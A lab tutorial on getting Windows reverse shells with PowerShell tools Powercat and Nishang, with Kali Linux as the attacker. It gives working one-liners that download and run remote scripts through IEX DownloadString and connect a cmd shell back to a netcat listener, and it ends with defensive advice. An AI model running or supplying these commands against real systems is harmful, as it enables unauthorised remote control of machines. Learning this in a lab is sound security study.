# PowerShell: Windows Reverse Shell

In this lab, we explore how to acquire a reverse shell using PowerShell scripts on the Windows platform. Kali Linux is the attacking machine, and Windows 10 is the target.

## Powercat

Powercat is a PowerShell tool that replicates classic Netcat features but is written entirely in PowerShell.  
It is used for:
- Port listening & connections (setting up listeners or connecting to other systems)
- File transfers (sending and receiving files across the network)
- Tunneling & relays (forwarding traffic between hosts/ports)
- Reverse/Bind shells (obtaining command-line access on remote systems for security testing)

### Download Powercat
Let's first download Powercat from the GitHub link below. Assuming this is the link the user used to download a file.
wget https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1

![Downloading Powercat](Images/DownloadingPowercat.png)

### Transfer Powercat Using Python

Start a Python web server to enable file transfer:
python3 -m http.server 80

![Starting Python server](Images/StartingPythonserver.png)

### Set Up Netcat Listener

In a new terminal run:
nc -vlp 4444.

![nc -vlp 4444](Images/nc-vlp4444%20.png)

### Run Powercat on Windows Target

Run this in PowerShell or Command Prompt:

powershell -c "IEX(New-Object System.Net.WebClient).DownloadString('http://kali-ip/powercat.ps1');powercat -c kali-ip -p 4444 -e cmd"

![Running Powercat](Images/runninginPowershell.png)

A reverse shell should be established. Run `whoami` to confirm it works:

![Reverse shell confirmed](Images/Revershellconfirmed.png)

---

## Invoke-PowerShellTcp (Nishang)

[Nishang](https://github.com/samratashok/nishang) is a PowerShell framework for offensive security and red teaming.

### Download Nishang Reverse Shell Script

Download by running:
wget https://raw.githubusercontent.com/samratashok/nishang/master/Shells/Invoke-PowerShellTcp.ps1

![Downloading Nishang](Images/DownloadingNishang.png)

Transfer with a Python server:

start python server.
python3 -m http.server 80

![Python server for Nishang](Images/runningpythonserverinnishangpng.png)

Set up the listener by running:
nc -vlp 4444

![nc -vlp 4444 for Nishang](Images/nishangnc-vlp4444.png)

### Execute Nishang on Windows Target

Run in PowerShell:

powershell iex (New-Object Net.WebClient).DownloadString('http://<kali-ip>/Invoke-PowerShellTcp.ps1');Invoke-PowerShellTcp -Reverse -IPAddress <kali-ip> -Port 4444

![Invoke command](Images/Invoke-command.png)

You should get a reverse shell again. Run `whoami` to confirm success:

![Reverse shell whoami](Images/whoami-commandpng.png)


## Conclusion

This lab demonstrated how attackers can leverage PowerShell to establish reverse shells on Windows systems using tools such as Powercat and Nishang. By automating file transfers and command execution, these techniques highlight the importance of monitoring PowerShell activity and securing endpoints against unauthorized access. Applying proper network segmentation, restricting script execution, and using logging or endpoint protection solutions are essential for defending against these kinds of threats.

## references
https://github.com/samratashok/nishang

https://github.com/secabstraction/PowerCat
